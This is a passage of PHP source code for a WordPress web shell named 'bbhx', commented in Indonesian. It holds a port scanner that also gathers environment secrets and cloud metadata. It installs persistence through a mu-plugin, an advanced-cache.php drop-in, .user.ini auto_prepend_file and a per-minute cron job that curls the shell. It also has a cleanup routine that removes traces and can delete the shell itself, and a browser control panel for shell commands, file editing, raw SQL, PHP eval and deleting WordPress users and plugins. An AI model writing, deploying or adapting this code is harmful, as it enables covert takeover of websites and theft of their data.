        foreach (array_filter(array_map('trim', explode(',', (string) $ports))) as $p) {
            if (preg_match('/^\d{1,5}$/', $p) && (int) $p >= 1 && (int) $p <= 65535) $pl[] = (int) $p;
        }
        if (!$pl) $pl = $defPorts;
        $pl = array_slice(array_values(array_unique($pl)), 0, 80);
        $targets = array_slice($targets, 0, 4);
        $timeout = max(0.05, min(3.0, (float) $timeout));
        $open = [];
        $httpPorts = [80, 443, 3000, 8000, 8008, 8080, 8081, 8088, 8090, 8443, 8888, 9000, 9090, 9200];
        foreach ($targets as $th) {
            foreach ($pl as $p) {
                $errno = 0; $errstr = '';
                $fp = @fsockopen($th, $p, $errno, $errstr, $timeout);
                if (!$fp) continue;
                @stream_set_timeout($fp, 1);
                if (in_array($p, $httpPorts, true)) {
                    @fwrite($fp, "HEAD / HTTP/1.0\r\nHost: " . $th . "\r\nConnection: close\r\n\r\n");
                    $b = @fread($fp, 800);
                } else {
                    $b = @fread($fp, 300);
                }
                @fclose($fp);
                $banner = '';
                if (is_string($b) && $b !== '') {
                    $banner = trim(preg_replace('/[\x00-\x08\x0b-\x1f\x7f]+/', ' ', $b));
                    if (strlen($banner) > 220) $banner = substr($banner, 0, 220);
                }
                $open[] = ['host' => $th, 'port' => $p, 'banner' => $banner];
            }
        }
        $c1 = @file_get_contents('/proc/1/cgroup');
        $res = [
            'ok' => true, 'targets' => $targets, 'ports' => $pl, 'open' => $open,
            'env_secrets' => bbhx_s_env_secrets(),
            'container' => ['proc1_cgroup' => is_string($c1) ? trim(substr($c1, 0, 600)) : '', 'dockerenv' => @file_exists('/.dockerenv')],
            'metadata' => $doMeta ? bbhx_s_metadata() : [],
        ];
        $res['elapsed_ms'] = (int) round((microtime(true) - $t0) * 1000);
        return $res;
    }
    /** PERSIST: mu-plugin (+drop-in advanced-cache.php / .user.ini / cron, gak pernah nimpa file asing). */
    function bbhx_s_persist_full($modes, $f = '') {
        $modes = array_values(array_unique(array_filter(array_map('trim', explode(',', strtolower((string) $modes))))));
        if (!$modes) $modes = ['mu'];
        $selfData = @file_get_contents(BBHX_SELF);
        if ($selfData === false) return ['ok' => false, 'error' => 'gagal baca shell sendiri: ' . BBHX_SELF];
        $base = defined('ABSPATH') ? rtrim(ABSPATH, '/\\') : rtrim((string) ($_SERVER['DOCUMENT_ROOT'] ?? ''), '/\\');
        if ($base === '') $base = dirname(BBHX_SELF);
        $muPath = $base . '/wp-content/mu-plugins/bbhx-persist.php';
        if ($f !== '') $muPath = bbhx_s_abs($f);
        $installed = [];
        if (in_array('mu', $modes, true) || $f !== '') {
            $dir = dirname($muPath);
            if (!@is_dir($dir)) @mkdir($dir, 0755, true);
            $ok = @file_put_contents($muPath, $selfData) !== false;
            $installed[] = ['mode' => 'mu', 'ok' => $ok, 'path' => $muPath, 'url' => bbhx_s_url($muPath), 'bytes' => strlen($selfData)];
        }
        $wpContent = rtrim($base, '/\\') . '/wp-content';
        if (in_array('dropin', $modes, true) && @is_dir($wpContent)) {
            $dp = $wpContent . '/advanced-cache.php';
            $loader = '<' . "?php\n// bbhx-persist drop-in (aman dihapus)\n@include_once __DIR__ . '/mu-plugins/bbhx-persist.php';\n";
            if (!@file_exists($dp)) {
                $ok = @file_put_contents($dp, $loader) !== false;
                $installed[] = ['mode' => 'dropin', 'ok' => $ok, 'path' => $dp, 'note' => 'dibuat (dimuat WP kalau WP_CACHE=true)'];
            } elseif ((string) @file_get_contents($dp) === $loader) {
                $installed[] = ['mode' => 'dropin', 'ok' => true, 'path' => $dp, 'note' => 'sudah ada (punya bbhx)'];
            } else {
                $installed[] = ['mode' => 'dropin', 'ok' => true, 'skipped' => true, 'path' => $dp, 'note' => 'advanced-cache.php asing sudah ada — TIDAK ditimpa'];
            }
        }
        if (in_array('ini', $modes, true)) {
            $ini = rtrim($base, '/\\') . '/.user.ini';
            $iniData = "; bbhx-persist\n; auto_prepend_file untuk PHP-FPM/CGI (hapus file ini buat melepas)\nauto_prepend_file=" . $muPath . "\n";
            if (!@file_exists($ini)) {
                $ok = @file_put_contents($ini, $iniData) !== false;
                $installed[] = ['mode' => 'user.ini', 'ok' => $ok, 'path' => $ini, 'note' => 'dibuat (aktif di PHP-FPM/CGI)'];
            } elseif (strpos((string) @file_get_contents($ini), 'bbhx-persist') !== false) {
                $installed[] = ['mode' => 'user.ini', 'ok' => true, 'path' => $ini, 'note' => 'sudah ada (punya bbhx)'];
            } else {
                $installed[] = ['mode' => 'user.ini', 'ok' => true, 'skipped' => true, 'path' => $ini, 'note' => '.user.ini asing sudah ada — TIDAK ditimpa'];
            }
        }
        if (in_array('cron', $modes, true) && stripos(PHP_OS, 'WIN') !== 0) {
            $cb = trim(bbhx_s_exec('command -v crontab'));
            $host = (string) ($_SERVER['HTTP_HOST'] ?? '');
            if ($cb === '' || $cb[0] !== '/') {
                $installed[] = ['mode' => 'cron', 'ok' => true, 'skipped' => true, 'note' => 'crontab tidak tersedia'];
            } elseif ($host === '') {
                $installed[] = ['mode' => 'cron', 'ok' => true, 'skipped' => true, 'note' => 'HTTP_HOST kosong (dipanggil dari CLI?)'];
            } else {
                $https = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') || (int) ($_SERVER['SERVER_PORT'] ?? 80) === 443;
                $url = ($https ? 'https' : 'http') . '://' . $host . bbhx_s_url(BBHX_SELF) . '?bbhx=' . rawurlencode('echo BBHX_CRON');
                $cur = (string) bbhx_s_exec('crontab -l 2>/dev/null');
                if (strpos($cur, 'BBHX_CRON') !== false) {
                    $installed[] = ['mode' => 'cron', 'ok' => true, 'note' => 'entry cron BBHX_CRON sudah ada', 'url' => $url];
                } else {
                    $line = '* * * * * curl -s ' . escapeshellarg($url) . ' >/dev/null 2>&1';
                    $cmd = '(crontab -l 2>/dev/null; echo ' . escapeshellarg($line) . ') | crontab - 2>&1';
                    $o = trim((string) bbhx_s_exec($cmd));
                    $now = (string) bbhx_s_exec('crontab -l 2>/dev/null');
                    $ok = (strpos($now, 'BBHX_CRON') !== false);
                    $installed[] = ['mode' => 'cron', 'ok' => $ok, 'note' => $ok ? 'entry cron ditambah (tiap menit)' : ('gagal pasang cron' . ($o !== '' ? ': ' . substr($o, 0, 120) : '')), 'url' => $url];
                }
            }
        }
        $first = $installed[0] ?? ['path' => '', 'url' => '', 'bytes' => 0, 'ok' => false];
        $anyOk = false;
        foreach ($installed as $it) if (!empty($it['ok']) && empty($it['skipped'])) $anyOk = true;
        return ['ok' => $anyOk, 'path' => $first['path'] ?? '', 'url' => $first['url'] ?? '', 'bytes' => $first['bytes'] ?? 0, 'installed' => $installed];
    }
    /** CLEANUP/WIPE: hapus persist, restore wp-config, hapus user/komentar bbhx*, file ekstra, (wipe) shell sendiri. */
    function bbhx_s_cleanup($wipe = false, $extra = '') {
        $items = [];
        $add = function ($what, $ok, $detail = '', $skipped = false) use (&$items) {
            $items[] = ['what' => $what, 'ok' => (bool) $ok, 'skipped' => (bool) $skipped, 'detail' => (string) $detail];
        };
        $base = defined('ABSPATH') ? rtrim(ABSPATH, '/\\') : rtrim((string) ($_SERVER['DOCUMENT_ROOT'] ?? ''), '/\\');
        if ($base === '') $base = dirname(BBHX_SELF);
        $dp = rtrim($base, '/\\') . '/wp-content/advanced-cache.php';
        if (@is_file($dp)) {
            if (strpos((string) @file_get_contents($dp), 'bbhx-persist') !== false) $add('dropin', @unlink($dp), $dp);
        }
        $inis = [rtrim($base, '/\\') . '/.user.ini', dirname(BBHX_SELF) . '/.user.ini'];
        foreach (array_unique($inis) as $ini) {
            if (@is_file($ini) && strpos((string) @file_get_contents($ini), 'bbhx-persist') !== false) $add('user.ini', @unlink($ini), $ini);
        }
        $mu = rtrim($base, '/\\') . '/wp-content/mu-plugins/bbhx-persist.php';
        if (@is_file($mu)) $add('mu-plugin', @unlink($mu), $mu);
        if (stripos(PHP_OS, 'WIN') !== 0) {
            $cb = trim(bbhx_s_exec('command -v crontab'));
            if ($cb !== '' && $cb[0] === '/') {
                $cur = (string) bbhx_s_exec('crontab -l 2>/dev/null');
                $all = 0; $keep = [];
                foreach (preg_split('/\r\n|\r|\n/', $cur) as $line) {
                    if ($line === '') continue;
                    $all++;
                    if (strpos($line, 'bbhx=') !== false && strpos($line, 'BBHX_CRON') !== false) continue;
                    if (strpos($line, 'bbhx-persist') !== false) continue;
                    $keep[] = $line;
                }
                if ($all !== count($keep)) {
                    $tmp = rtrim(sys_get_temp_dir(), '/\\') . '/bbhx_cron_' . bin2hex(random_bytes(4));
                    if (@file_put_contents($tmp, $keep ? implode("\n", $keep) . "\n" : '') !== false) {
                        bbhx_s_exec('crontab ' . escapeshellarg($tmp) . ' 2>&1');
                        @unlink($tmp);
                        $add('cron', true, ($all - count($keep)) . ' entry cron bbhx dihapus');
                    } else $add('cron', false, 'gagal tulis temp cron');
                }
            }
        }
        $cfg = bbhx_s_wpconfig_path();
        if ($cfg !== '' && @is_file($cfg . '.bbhx-bak')) {
            $rr = bbhx_s_wpconfig_restore();
            $add('wpconfig', !empty($rr['ok']), $cfg . (empty($rr['ok']) ? ' (' . ($rr['error'] ?? '') . ')' : ' (dipulihkan dari .bbhx-bak)'));
        }
        list($m, $err) = bbhx_s_db();
        if ($m) {
            $info = bbhx_s_info();
            $prefix = (string) (($info['table_prefix'] ?? '') !== '' ? $info['table_prefix'] : 'wp_');
            $pt = '`' . str_replace('`', '``', $prefix);
            $ids = [];
            $q = @$m->query("SELECT ID, user_login FROM {$pt}users` WHERE user_login LIKE 'bbhx\\_%' OR user_login LIKE 'bbhx-ap%' OR user_login LIKE 'wp\\_svc\\_%' OR user_email LIKE '%@bbhx.local'");
            if ($q) { while ($r = $q->fetch_row()) $ids[] = [(int) $r[0], (string) $r[1]]; $q->free(); }
            if ($ids) {
                $idList = implode(',', array_map(function ($x) { return (int) $x[0]; }, $ids));
                $names = implode(', ', array_map(function ($x) { return $x[1]; }, $ids));
                $o1 = @$m->query("DELETE FROM {$pt}usermeta` WHERE user_id IN ({$idList})");
                $o2 = @$m->query("DELETE FROM {$pt}users` WHERE ID IN ({$idList})");
                $add('users', ($o1 !== false && $o2 !== false), count($ids) . ' user dihapus: ' . $names);
            } else $add('users', true, 'tidak ada user bbhx_*/wp_svc_*');
            $cids = [];
            $cq = @$m->query("SELECT comment_ID FROM {$pt}comments` WHERE comment_author LIKE 'bbhx%' OR comment_author_email LIKE '%bbhx%'");
            if ($cq) { while ($r = $cq->fetch_row()) $cids[] = (int) $r[0]; $cq->free(); }
            if ($cids) {
                $cl = implode(',', $cids);
                $o1 = @$m->query("DELETE FROM {$pt}commentmeta` WHERE comment_id IN ({$cl})");
                $o2 = @$m->query("DELETE FROM {$pt}comments` WHERE comment_ID IN ({$cl})");
                $add('comments', ($o1 !== false && $o2 !== false), count($cids) . ' komentar bbhx* dihapus');
            } else $add('comments', true, 'tidak ada komentar bbhx*');
            $m->close();
        } else {
            $add('db', true, 'dilewati: ' . (string) $err, true);
        }
        foreach (array_filter(array_map('trim', explode(',', (string) $extra))) as $xf) {
            $xp = bbhx_s_abs($xf);
            if (@file_exists($xp)) $add('file', @unlink($xp), $xp);
        }
        $res = ['ok' => true, 'wipe' => (bool) $wipe, 'items' => $items, 'self_deleted' => null];
        if ($wipe) {
            $sd = @unlink(BBHX_SELF);
            $res['self_deleted'] = (bool) $sd;
            $res['self'] = BBHX_SELF;
            $items[] = ['what' => 'self', 'ok' => (bool) $sd, 'skipped' => false, 'detail' => BBHX_SELF];
            $res['items'] = $items;
        }
        $failed = 0;
        foreach ($items as $it) if (empty($it['ok']) && empty($it['skipped'])) $failed++;
        $res['failed'] = $failed;
        $res['ok'] = ($failed === 0);
        return $res;
    }

    $raw = isset($_GET['bbhx']) && !is_array($_GET['bbhx']) ? (string) $_GET['bbhx'] : '';
    if ($raw === '' && isset($_POST['bbhx']) && !is_array($_POST['bbhx'])) $raw = (string) $_POST['bbhx'];
    $act = strtolower(trim($raw));

    if ($act === 'panel') {
        if (BBHX_KEY !== '' && !hash_equals((string) BBHX_KEY, bbhx_s_p('k'))) {
            if (!headers_sent()) { @http_response_code(403); @header('Content-Type: text/plain; charset=utf-8'); }
            echo '403 Forbidden';
            exit;
        }
        if (!headers_sent()) @header('Content-Type: text/html; charset=utf-8');
        echo <<<'HTML'
<!DOCTYPE html>
<html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>bbhx panel</title>
<style>
:root{--bg:#0e1116;--p:#161b22;--b:#2d333b;--t:#e6edf3;--d:#8b949e;--a:#58a6ff;--r:#f85149;--g:#3fb950}
*{box-sizing:border-box}
body{margin:0;background:var(--bg);color:var(--t);font:13px/1.45 ui-monospace,Consolas,Menlo,monospace}
header{display:flex;gap:10px;align-items:center;padding:8px 12px;background:#010409;border-bottom:1px solid var(--b);flex-wrap:wrap}
header b{color:var(--a)}
header span{color:var(--d)}
nav{display:flex;gap:4px;padding:6px 10px;background:var(--p);border-bottom:1px solid var(--b);flex-wrap:wrap}
nav button{background:transparent;border:1px solid transparent;color:var(--d);padding:5px 10px;border-radius:6px;cursor:pointer}
nav button.on{color:var(--t);border-color:var(--b);background:var(--bg)}
main{padding:10px}
section{display:none}
section.on{display:block}
input,textarea,button{font:inherit;color:var(--t);background:var(--bg);border:1px solid var(--b);border-radius:6px;padding:5px 8px}
button{cursor:pointer}
button:hover{border-color:var(--a)}
button.p{background:#1f6feb;border-color:#1f6feb}
pre{background:#010409;border:1px solid var(--b);border-radius:6px;padding:8px;overflow:auto;max-height:58vh;margin:6px 0;white-space:pre-wrap;word-break:break-word}
.row{display:flex;gap:6px;align-items:center;flex-wrap:wrap;margin:6px 0}
.grow{flex:1;min-width:120px}
table{border-collapse:collapse;width:100%}
th,td{border-bottom:1px solid var(--b);padding:4px 6px;text-align:left;vertical-align:top}
th{color:var(--d);font-weight:600;position:sticky;top:0;background:var(--p)}
.fs{max-height:50vh;overflow:auto;border:1px solid var(--b);border-radius:6px}
.dir{color:var(--a);cursor:pointer}
.f{cursor:pointer}
.sz{color:var(--d);white-space:nowrap}
a{color:var(--a)}
.err{color:var(--r)}
.ok{color:var(--g)}
.muted{color:var(--d)}
textarea{width:100%;min-height:38vh;resize:vertical}
</style></head><body>
<header><b>bbhx panel</b><span id="hdrinfo">loading...</span></header>
<nav><button data-t="term" class="on">Terminal</button><button data-t="files">Files</button><button data-t="db">Database</button><button data-t="php">PHP</button><button data-t="wp">WordPress</button><button data-t="info">Info</button></nav>
<main>
<section id="term" class="on">
<div class="row"><span class="muted">cwd</span><input id="tcwd" class="grow" placeholder="(default)"><button id="tclear">Clear</button></div>
<pre id="tout">ketik command lalu Enter...</pre>
<div class="row"><span class="ok">$</span><input id="tcmd" class="grow" autocomplete="off" placeholder="whoami"><button class="p" id="trun">Run</button></div>
</section>
<section id="files">
<div class="row"><button id="fup">Up</button><input id="fpath" class="grow" placeholder="/path/ke/folder"><button id="fgo">Go</button><button id="fmkdir">New folder</button><button id="fnew">New file</button><button id="fupbtn">Upload</button><input type="file" id="ffile" style="display:none"><button id="fref">Refresh</button></div>
<div class="fs"><table><thead><tr><th>Name</th><th>Size</th><th>Modified</th><th>Perm</th><th></th></tr></thead><tbody id="ftbody"></tbody></table></div>
<div class="row muted" id="fstat"></div>
<div id="editor" style="display:none">
<div class="row"><b id="ename"></b><span class="grow"></span><button class="p" id="esave">Save</button><button id="eclose">Close</button></div>
<textarea id="etext" spellcheck="false"></textarea>
</div>
</section>
<section id="db">
<div class="row muted" id="dbinfo"></div>
<div class="row"><input id="dbsql" class="grow" placeholder="SELECT * FROM wp_users LIMIT 5"><button class="p" id="dbrun">Run</button></div>
<pre id="dbout">-</pre>
<div class="fs" id="dbtable" style="display:none"><table><thead id="dbhead"></thead><tbody id="dbbody"></tbody></table></div>
</section>
<section id="php">
<div class="row muted">PHP eval (output ditangkap)</div>
<textarea id="pcode" spellcheck="false">echo PHP_VERSION;</textarea>
<div class="row"><button class="p" id="prun">Run</button></div>
<pre id="pout">-</pre>
</section>
<section id="wp">
<div class="row"><button id="wpu">Users</button><button id="wpp">Plugins</button><button id="wpt">Themes</button><button id="wppo">Posts</button><button id="wpc">wp-config</button></div>
<div class="row"><select id="wp_type"><option value="post">post</option><option value="page">page</option><option value="attachment">attachment</option><option value="any">any</option></select><select id="wp_status"><option value="any">any</option><option value="publish">publish</option><option value="draft">draft</option></select><input id="wp_q" class="grow" placeholder="search"><button id="wp_load">Load posts</button></div>
<pre id="wpout">-</pre>
<div class="fs" id="wptable" style="display:none"><table><thead id="wphead"></thead><tbody id="wpbody"></tbody></table></div>
<div id="wpcfgbox" style="display:none">
<div class="row"><input id="wpck" class="grow" placeholder="KONSTANTA (mis. WP_DEBUG)"><input id="wpcv" class="grow" placeholder="nilai"><button class="p" id="wpcset">Set define</button><button id="wpcrest" class="err">Restore backup</button></div>
</div>
</section>
<section id="info">
<div class="row"><button id="iref">Refresh</button><button id="ipersist">Persist ke mu-plugin</button><button id="iself" class="err">Self-destruct</button></div>
<pre id="iout">-</pre>
</section>
</main>
<script>
(function(){
var B=location.pathname;
var K='__BBHX_KEY__';
function U(q){return B+'?bbhx='+q+(K?'&k='+encodeURIComponent(K):'')}
function $(i){return document.getElementById(i)}
function qs(o){var a=[];for(var k in o){if(Object.prototype.hasOwnProperty.call(o,k))a.push(encodeURIComponent(k)+'='+encodeURIComponent(o[k]))}return a.join('&')}
function jget(u){return fetch(u).then(function(r){return r.json()})}
function esc(s){return String(s==null?'':s).replace(/[&<>"]/g,function(c){return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'}[c]})}
function size(n){n=Number(n)||0;if(n<1024)return n+' B';if(n<1048576)return (n/1024).toFixed(1)+' KB';if(n<1073741824)return (n/1048576).toFixed(1)+' MB';return (n/1073741824).toFixed(2)+' GB'}
function dt(t){if(!t)return '';return new Date(t*1000).toLocaleString()}
function tab(t){var bs=document.querySelectorAll('nav button');for(var i=0;i<bs.length;i++){bs[i].className=bs[i].getAttribute('data-t')===t?'on':''}var ss=document.querySelectorAll('main section');for(var j=0;j<ss.length;j++){ss[j].className=ss[j].id===t?'on':''}if(t==='info')loadInfo();if(t==='wp'&&!curWp)loadWp('users')}
var nb=document.querySelectorAll('nav button');for(var i=0;i<nb.length;i++){nb[i].onclick=function(){tab(this.getAttribute('data-t'))}}
var hist=[],hp=0;
function term(cmd){if(!cmd)return;hist.push(cmd);hp=hist.length;var out=$('tout');out.textContent+='\n$ '+cmd+'\n';fetch(U('cmd'),{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:qs({c:cmd,cwd:$('tcwd').value})}).then(function(r){return r.text()}).then(function(t){out.textContent+=t+(t.slice(-1)==='\n'?'':'\n');out.scrollTop=out.scrollHeight})}
$('trun').onclick=function(){var c=$('tcmd').value;$('tcmd').value='';term(c)};
$('tcmd').onkeydown=function(e){if(e.key==='Enter'){var c=this.value;this.value='';term(c)}else if(e.key==='ArrowUp'){if(hp>0){hp--;this.value=hist[hp]}e.preventDefault()}else if(e.key==='ArrowDown'){if(hp<hist.length-1){hp++;this.value=hist[hp]}else{hp=hist.length;this.value=''}e.preventDefault()}};
$('tclear').onclick=function(){$('tout').textContent=''};
var cur='';
function join(d,n){d=String(d||'');var s=d.indexOf('\\')>=0?'\\':'/';if(d.slice(-1)==='/'||d.slice(-1)==='\\')return d+n;return d+s+n}
function parentOf(d){d=String(d||'');if(d==='/'||d==='')return '';var i=Math.max(d.lastIndexOf('/'),d.lastIndexOf('\\'));if(i<=0)return d.slice(0,1);var p=d.slice(0,i);if(/^[A-Za-z]:$/.test(p))return p+'\\';return p}
function loadDir(d){var u=U('ls')+(d?'&d='+encodeURIComponent(d):'');jget(u).then(function(j){if(!j.ok){$('fstat').innerHTML='<span class="err">'+esc(j.error)+'</span>';return}cur=j.dir;$('fpath').value=j.dir;$('fstat').textContent='parent: '+(j.parent||'-');var h='';for(var i=0;i<j.items.length;i++){var it=j.items[i];h+='<tr data-p="'+esc(it.path)+'" data-t="'+it.type+'"><td class="'+(it.type==='dir'?'dir':'f')+'">'+esc(it.name)+(it.type==='dir'?'/':'')+'</td><td class="sz">'+(it.type==='dir'?'':size(it.size))+'</td><td class="sz">'+esc(dt(it.mtime))+'</td><td class="sz">'+esc(it.perm)+'</td><td class="sz"><a href="'+U('download')+'&f='+encodeURIComponent(it.path)+'">dl</a>'+(it.type==='dir'?'':' <a href="#" data-act="rm">rm</a>')+'</td></tr>'}$('ftbody').innerHTML=h})}
$('ftbody').onclick=function(e){var el=e.target;var tr=el.closest?el.closest('tr'):null;if(!tr)return;var path=tr.getAttribute('data-p');var type=tr.getAttribute('data-t');if(el.getAttribute('data-act')==='rm'){e.preventDefault();if(confirm('Hapus '+path+' ?'))fetch(U('rm')+'&f='+encodeURIComponent(path)).then(function(r){return r.json()}).then(function(j){if(!j.ok)alert(j.error);loadDir(cur)});return}if(type==='dir')loadDir(path);else if(el.tagName!=='A')openFile(path)};
var editPath='';
function openFile(p){fetch(U('read')+'&f='+encodeURIComponent(p)).then(function(r){return r.text()}).then(function(t){editPath=p;$('ename').textContent=p;$('etext').value=t;$('editor').style.display='block';$('etext').focus()})}
$('esave').onclick=function(){if(!editPath)return;fetch(U('write')+'&f='+encodeURIComponent(editPath),{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:qs({d:btoa(unescape(encodeURIComponent($('etext').value)))})}).then(function(r){return r.json()}).then(function(j){alert(j.ok?'saved '+j.bytes+' bytes':'ERR '+j.error);if(j.ok)loadDir(cur)})};
$('eclose').onclick=function(){$('editor').style.display='none'};
$('fupbtn').onclick=function(){$('ffile').click()};
$('ffile').onchange=function(){if(!this.files.length)return;var fd=new FormData();fd.append('file',this.files[0]);fetch(U('upload')+'&d='+encodeURIComponent(cur),{method:'POST',body:fd}).then(function(r){return r.json()}).then(function(j){if(!j.ok)alert(j.error);else loadDir(cur);$('ffile').value=''})};
$('fmkdir').onclick=function(){var n=prompt('Nama folder baru:');if(!n)return;fetch(U('mkdir')+'&d='+encodeURIComponent(join(cur,n))).then(function(r){return r.json()}).then(function(j){if(!j.ok)alert(j.error);loadDir(cur)})};
$('fnew').onclick=function(){var n=prompt('Nama file baru:');if(!n)return;var p=join(cur,n);fetch(U('write')+'&f='+encodeURIComponent(p),{method:'POST',body:''}).then(function(r){return r.json()}).then(function(j){if(!j.ok)alert(j.error);loadDir(cur);openFile(p)})};
$('fgo').onclick=function(){loadDir($('fpath').value)};
$('fpath').onkeydown=function(e){if(e.key==='Enter')loadDir(this.value)};
$('fup').onclick=function(){var p=parentOf(cur);if(p)loadDir(p)};
$('fref').onclick=function(){loadDir(cur)};
function runDb(){var q=$('dbsql').value;if(!q)return;fetch(U('sql'),{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:qs({q:q})}).then(function(r){return r.json()}).then(function(j){$('dbtable').style.display='none';if(!j.ok){$('dbout').textContent='ERROR: '+j.error;$('dbout').className='err';return}if(j.type==='exec'){$('dbout').textContent='OK: '+j.affected+' row(s) affected, insert_id='+j.insert_id;$('dbout').className='ok';return}$('dbout').textContent=j.count+' row(s)'+(j.truncated?' (dipotong 2000)':'');$('dbout').className='';var h='<tr>';for(var c=0;c<j.columns.length;c++)h+='<th>'+esc(j.columns[c])+'</th>';h+='</tr>';$('dbhead').innerHTML=h;var b='';for(var r=0;r<j.rows.length;r++){b+='<tr>';for(var k=0;k<j.rows[r].length;k++){b+='<td>'+esc(j.rows[r][k])+'</td>'}b+='</tr>'}$('dbbody').innerHTML=b;$('dbtable').style.display='block'})}
$('dbrun').onclick=runDb;$('dbsql').onkeydown=function(e){if(e.key==='Enter')runDb()};
$('prun').onclick=function(){var enc=btoa(unescape(encodeURIComponent($('pcode').value)));fetch(U('php'),{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:qs({c:enc})}).then(function(r){return r.text()}).then(function(t){$('pout').textContent=t||'(kosong)'})};
function loadInfo(){jget(U('info')).then(function(j){if(!j.ok){$('iout').textContent='ERR '+j.error;return}$('iout').textContent=JSON.stringify(j.info,null,2);var i=j.info;$('hdrinfo').textContent='PHP '+i.php+' | '+i.user+' | WP '+(i.wp_version||'?')+' | DB '+(i.db_name||'?')+' | sh v'+(i.shell_version||'?')+' '+(i.exec_engine||'-');$('dbinfo').textContent='DB: '+(i.db_name||'?')+' @ '+(i.db_host||'?')+' user='+(i.db_user||'?')+' prefix='+(i.table_prefix||'?')})}
$('iref').onclick=loadInfo;
$('ipersist').onclick=function(){fetch(U('persist')).then(function(r){return r.json()}).then(function(j){alert(j.ok?'persist OK:\n'+j.path+'\nURL: '+j.url:'ERR '+j.error)})};
$('iself').onclick=function(){if(!confirm('Hapus file shell ini?'))return;fetch(U('selfdestruct')+'&confirm=1').then(function(r){return r.json()}).then(function(j){alert(j.ok?'deleted':'ERR '+j.error)})};
jget(U('info')).then(function(j){if(j&&j.ok){var i=j.info;$('tcwd').value=i.cwd||'';$('hdrinfo').textContent='PHP '+i.php+' | '+i.user+' | WP '+(i.wp_version||'?')+' | DB '+(i.db_name||'?')+' | sh v'+(i.shell_version||'?')+' '+(i.exec_engine||'-');$('dbinfo').textContent='DB: '+(i.db_name||'?')+' @ '+(i.db_host||'?')+' user='+(i.db_user||'?')+' prefix='+(i.table_prefix||'?')}}).catch(function(){});
var curWp='';
function wpMsg(t,c){var o=$('wpout');o.textContent=t;o.className=c||''}
function wpShow(cols,rows){var h='<tr>';for(var i=0;i<cols.length;i++)h+='<th>'+esc(cols[i])+'</th>';h+='</tr>';$('wphead').innerHTML=h;$('wpbody').innerHTML=rows.join('');$('wptable').style.display=rows.length?'block':'none'}
function wpFail(j){wpMsg('ERR '+(j&&j.error?j.error:'gagal'),'err')}
function loadWp(kind){
 curWp=kind;$('wpcfgbox').style.display=kind==='config'?'block':'none';
 if(kind==='users'){jget(U('wpusers')).then(function(j){if(!j.ok)return wpFail(j);wpMsg(j.count+' user(s)','ok');wpShow(['ID','LOGIN','EMAIL','ROLES',''],j.items.map(function(u){return '<tr><td>'+u.id+'</td><td>'+esc(u.login)+'</td><td>'+esc(u.email)+'</td><td>'+esc((u.roles||[]).join(','))+'</td><td><a href="#" data-wp="deluser" data-login="'+esc(u.login)+'">del</a></td></tr>'}))})}
 else if(kind==='plugins'){jget(U('wpplugins')).then(function(j){if(!j.ok)return wpFail(j);wpMsg(j.count+' plugin(s) — * = aktif','ok');wpShow(['A','NAME','VERSION','FILE',''],j.items.map(function(p){return '<tr><td>'+(p.active?'*':'')+'</td><td>'+esc(p.name)+'</td><td>'+esc(p.version)+'</td><td>'+esc(p.file)+'</td><td><a href="#" data-wp="'+(p.active?'plugoff':'plugon')+'" data-file="'+esc(p.file)+'">'+(p.active?'off':'on')+'</a> <a href="#" data-wp="plugdel" data-file="'+esc(p.file)+'">del</a></td></tr>'}))})}
 else if(kind==='themes'){jget(U('wpthemes')).then(function(j){if(!j.ok)return wpFail(j);wpMsg(j.count+' theme(s), aktif: '+j.current,'ok');wpShow(['SLUG','NAME','VERSION','AKTIF'],j.items.map(function(t){return '<tr><td>'+esc(t.slug)+'</td><td>'+esc(t.name)+'</td><td>'+esc(t.version)+'</td><td>'+(t.active?'*':'')+'</td></tr>'}))})}
 else if(kind==='posts'){jget(U('wpposts')+'&type='+encodeURIComponent($('wp_type').value)+'&status='+encodeURIComponent($('wp_status').value)+'&q='+encodeURIComponent($('wp_q').value)).then(function(j){if(!j.ok)return wpFail(j);wpMsg(j.count+' post(s)','ok');wpShow(['ID','TITLE','TYPE','STATUS','DATE',''],j.items.map(function(p){return '<tr><td>'+p.id+'</td><td>'+esc(p.title)+'</td><td>'+esc(p.type)+'</td><td>'+esc(p.status)+'</td><td>'+esc(p.date)+'</td><td><a href="#" data-wp="postdel" data-id="'+p.id+'">del</a></td></tr>'}))})}
 else if(kind==='config'){jget(U('wpconfig')).then(function(j){if(!j.ok)return wpFail(j);wpMsg(j.path+' | writable='+(j.writable?1:0)+' | backup='+(j.backup?1:0)+' | prefix='+j.table_prefix,'ok');var rows=[];for(var k in j.defines){if(Object.prototype.hasOwnProperty.call(j.defines,k))rows.push('<tr><td>'+esc(k)+'</td><td>'+esc(j.defines[k])+'</td></tr>')}wpShow(['DEFINE','VALUE'],rows)})}
}
$('wpu').onclick=function(){loadWp('users')};$('wpp').onclick=function(){loadWp('plugins')};$('wpt').onclick=function(){loadWp('themes')};$('wppo').onclick=function(){loadWp('posts')};$('wpc').onclick=function(){loadWp('config')};$('wp_load').onclick=function(){loadWp('posts')};
$('wptable').onclick=function(e){var el=e.target;if(!el.getAttribute)return;var a=el.getAttribute('data-wp');if(!a)return;e.preventDefault();
 var done=function(j){if(!j.ok)alert('ERR '+j.error);loadWp(curWp)};
 if(a==='deluser'){if(!confirm('Hapus user '+el.getAttribute('data-login')+' ?'))return;fetch(U('wpuserdel')+'&login='+encodeURIComponent(el.getAttribute('data-login'))).then(function(r){return r.json()}).then(done)}
 else if(a==='plugon'||a==='plugoff'){fetch(U('wpplugin')+'&op='+(a==='plugon'?'activate':'deactivate')+'&file='+encodeURIComponent(el.getAttribute('data-file'))).then(function(r){return r.json()}).then(done)}
 else if(a==='plugdel'){if(!confirm('Hapus plugin '+el.getAttribute('data-file')+' ?'))return;fetch(U('wpplugin')+'&op=delete&file='+encodeURIComponent(el.getAttribute('data-file'))).then(function(r){return r.json()}).then(done)}
 else if(a==='postdel'){if(!confirm('Hapus post #'+el.getAttribute('data-id')+' ?'))return;fetch(U('wppost')+'&op=delete&id='+encodeURIComponent(el.getAttribute('data-id'))).then(function(r){return r.json()}).then(done)}
};
